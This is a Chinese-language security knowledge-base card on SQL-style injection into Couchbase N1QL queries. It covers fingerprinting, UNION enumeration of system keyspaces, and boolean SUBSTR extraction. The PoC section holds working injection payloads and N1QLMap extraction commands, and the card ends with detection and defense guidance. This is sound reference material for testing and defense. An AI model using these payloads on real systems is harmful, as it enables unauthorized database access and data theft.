---
id: web-generic-sqli-couchbase-n1ql-union-boolean-extraction
title: Couchbase N1QL 注入：ENCODE_JSON/system:keyspaces 指纹识别、UNION 枚举键空间与 SUBSTR 布尔逐字符提取
type: scenario
domain: web
path: web/generic/sqli
technique: couchbase-n1ql-injection-union-boolean
tags:
- nosql
- couchbase
- n1ql
- sqli
- union
- boolean-blind
- enumeration
- json
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-20'
updated: '2026-11-20'
verification:
  verified_by: verifier-V982
  verified_at: '2026-11-20T23:43:15+08:00'
  notes: 已对照原文核对：单引号触发code3000 syntax error指纹、ENCODE_JSON/META/system:keyspaces确认N1QL、UNION枚举system:datastores与keyspaces、SUBSTR(ENCODE_JSON(...))布尔逐字符提取与ORDER BY稳定排序、N1QLMap --datastores/--keyspaces/--extract/--query命令均与原文一致；文章未给Couchbase版本，未设affected_versions合理；PoC未执行
url: /docs/web/generic/sqli/web-generic-sqli-couchbase-n1ql-union-boolean-extraction/
draft: false
kb_aliases:
- N1QL 注入
- Couchbase 注入
- N1QLMap
- system:keyspaces 注入
- ENCODE_JSON 注入
- NoSQL 中的 SQL 注入
- Couchbase SQLi
---

## 一句话结论

当应用把用户输入直接拼进 Couchbase 的 N1QL 查询（`SELECT * FROM bucket WHERE city='<输入>'`）时，单引号会触发 `syntax error`；用 `ENCODE_JSON({})`、`META`、`system:keyspaces` 等 N1QL 专有语法可确认查询语言，用 `UNION SELECT * FROM system:keyspaces` 枚举数据存储与键空间，再用 `'{' = SUBSTR(ENCODE_JSON((SELECT ... ORDER BY ...)), 1, 1)` 这类布尔差分逐字符取出任意 JSON 文档；N1QLMap 可把该流程自动化。

## 原理

- **N1QL 与拼接点**：Couchbase Server 是文档型 NoSQL 数据库，N1QL（SQL for JSON）语法接近 SQL，支持 `SELECT`、`UNION`、`WHERE`、`ORDER BY`、`SUBSTR`、子查询等。应用若按字符串拼接构造 `SELECT * FROM beer-sample WHERE city='<city>'`，引号/布尔表达式即可改变查询结构。
- **报错即指纹之一**：输入单个 `'` 破坏语法，Couchbase 返回 `{"code":3000,"msg":"syntax error - at ..."}`，说明参数进入了查询。
- **确认是 N1QL 而非普通 SQL**：使用 N1QL 专有函数/系统键空间，例如 `ENCODE_JSON({})`、`META(...)`、`SELECT * FROM system:keyspaces`、`system:datastores`；这些在 MySQL/MSSQL 中不存在，返回正常或可识别的 JSON 即说明后端为 Couchbase。
- **系统键空间即元数据**：N1QL 逻辑层次中有 `system:datastores`、`system:keyspaces`、`system:nodes` 等系统键空间，可枚举数据存储 URI、bucket/keyspace 名称，为后续把查询指向目标 bucket 或做 SSRF 提供信息。
- **UNION 提取**：N1QL 支持 `UNION SELECT`，注入 `' AND '1'='0' UNION SELECT * FROM system:keyspaces WHERE '1'='1` 可把系统键空间记录直接作为结果返回，响应形如 `[{"keyspaces":{"datastore_id":"http://127.0.0.1:8091","id":"beer-sample",...}}]`。
- **布尔提取**：`ENCODE_JSON(子查询)` 把结果集序列化成 JSON 字符串；`SUBSTR(...,1,1)='{'` 可判断原始查询是否返回数据。把判断条件换成 `SUBSTR(ENCODE_JSON((SELECT ... ORDER BY id)), n, 1) = 'x'` 即可逐字符二分/枚举。`ORDER BY` 用于消除 Couchbase 返回顺序不固定带来的误差。
- **完整查询示例**：拼接后的后端语句为 `SELECT * FROM beer-sample WHERE city ='' AND '1'='0' UNION SELECT * FROM system:keyspaces WHERE '1'='1'`；注入点闭合原始单引号后，`UNION SELECT` 的结果直接混入应用返回的 JSON 数组。

## 触发条件

- 应用把请求参数（GET/POST/JSON 字段）以字符串拼接方式放入 N1QL 查询，未使用 N1QL 参数占位符/SDK 参数化。
- 攻击者可访问该接口；错误信息可回显（便于确认），或至少能通过响应内容/长度做布尔判断。
- Couchbase Query 服务（默认 8093）由应用后端可达；查询账号对目标 bucket/系统键空间有读权限（默认常见配置即可读 `system:keyspaces`）。
- 仅用于授权测试；枚举和提取的数据按最小化原则处理。

## 利用步骤

1. 在候选参数（如 `city`）注入 `'`，观察是否返回 Couchbase 语法错误（`code:3000, syntax error`）。
2. 指纹确认：依次尝试 `13373' OR ENCODE_JSON({}) == "{}" OR '1'='1`、`13373' OR ENCODE_JSON((SELECT * FROM system:keyspaces)) != "{}" OR '1'='1`、`13373' UNION SELECT * FROM system:keyspaces WHERE '1'='1`，返回正常/新增数据说明是 N1QL。
3. 枚举数据存储与键空间：`' AND '1'='0' UNION SELECT * FROM system:keyspaces WHERE '1'='1`，记录 `datastore_id`、`id`、`name`、`namespace_id`。
4. 布尔提取库内数据：构造 `New York' AND '{' = SUBSTR(ENCODE_JSON((SELECT * FROM system:keyspaces ORDER BY id)), 1, 1) AND '1'='1` 验证 oracle，再按位置/字符逐位替换 `SUBSTR` 的起点和比较字符；对目标 bucket 的子查询同理。
5. 自动化：用 N1QLMap，以 `*i*` 标记注入点、`--request` 读请求文件、`--keyword` 指定命中关键字，依次执行 `--datastores`、`--keyspaces`、`--extract <bucket>`、`--query '<N1QL>'`（配合 `ORDER BY META(T).id` 固定顺序）。
6. 记录可访问的 bucket 与文档结构，评估是否包含凭据/个人信息；按授权范围停止并报告。

## PoC

```http
GET /example/breweries?city=' HTTP/1.1
Host: target
```

```text
# 指纹：N1QL 专有函数/系统键空间
city=13373' OR ENCODE_JSON({}) == "{}" OR '1'='1
city=13373' OR ENCODE_JSON((SELECT * FROM system:keyspaces)) != "{}" OR '1'='1

# UNION 枚举键空间
city=' AND '1'='0' UNION SELECT * FROM system:keyspaces WHERE '1'='1

# ENCODE_JSON + SUBSTR 布尔提取（判断首字符是否 '{'）
city=New York' AND '{' = SUBSTR(ENCODE_JSON((SELECT * FROM system:keyspaces ORDER BY id)), 1, 1) AND '1'='1
```

```bash
# N1QLMap（以 *i* 标记参数注入点）
./n1qlMap.py http://target --request example_request.txt --keyword beer-sample --datastores
./n1qlMap.py http://target --request example_request.txt --keyword beer-sample --keyspaces "http://127.0.0.1:8091"
./n1qlMap.py http://target --request example_request.txt --keyword beer-sample --extract travel-sample
./n1qlMap.py http://target --request example_request.txt --keyword beer-sample --query 'SELECT * FROM `travel-sample` AS T ORDER BY META(T).id LIMIT 1'
```

## 变体与关联

- **数据库函数 SSRF**：N1QL 的 `CURL()` 函数可在查询内发起 HTTP 请求，注入后可升级为 SSRF，见 [[web-generic-ssrf-couchbase-n1ql-curl-function]]。
- **其他 NoSQL 注入**：MongoDB 的 `$where`/操作符注入等见 [[web-generic-sqli-mongodb-where-javascript-injection]]、[[web-generic-sqli-mongodb-expr-function-json-injection-blind]]；同为文档型 NoSQL，但语法与提取原语不同。
- **通用布尔/UNION 思路**：[[web-generic-sqli-union-seven-step-extraction]]、[[web-generic-sqli-boolean-blind-length-substr-intruder]] 的定列数/定长/逐字符流程同样适用于 N1QL，只是函数换成 `ENCODE_JSON`/`SUBSTR`。
- **工具**：N1QLMap 是 N1QL 注入的专用验证/提取工具（布尔技术、`--datastores/--keyspaces/--extract/--query/--curl`）；工具本身不是漏洞点。
- **变体**：`META(...).id` 可用于稳定排序；`system:datastores` 可拿内部 URI；若查询账号权限更大，可读取更多 bucket 甚至执行管理类语句。

## 检测与防御

- **检测**：N1QL 日志/查询审计中出现 `UNION SELECT`、`system:keyspaces`、`system:datastores`、`ENCODE_JSON`、`META(`、`SUBSTR(` 等非常规片段，或参数中出现单引号、注释符、布尔恒等式；应用日志出现 Couchbase `syntax error`；同一接口短时间大量结构相似的请求（布尔盲注）；N1QLMap 的 `*i*` 特征与固定 User-Agent（按需）。
- **防御**：使用 N1QL 参数化查询（SDK 的 `$1`/命名参数）或查询构造器，禁止拼接用户输入；对请求参数做类型/白名单校验；查询账号最小权限（只读必要 bucket，禁止访问不需要的系统键空间）；错误信息统一化，不向前端返回数据库语法错误；限制 Query 服务的网络暴露；WAF/网关对 `UNION`、系统键空间与 N1QL 函数关键字告警。
- **应急**：发现注入后轮换 Couchbase 查询账号凭据、审计被访问的 bucket/文档、检查是否通过 `CURL()` 发起过外连（见 SSRF 卡）；修复拼接代码并回归测试。
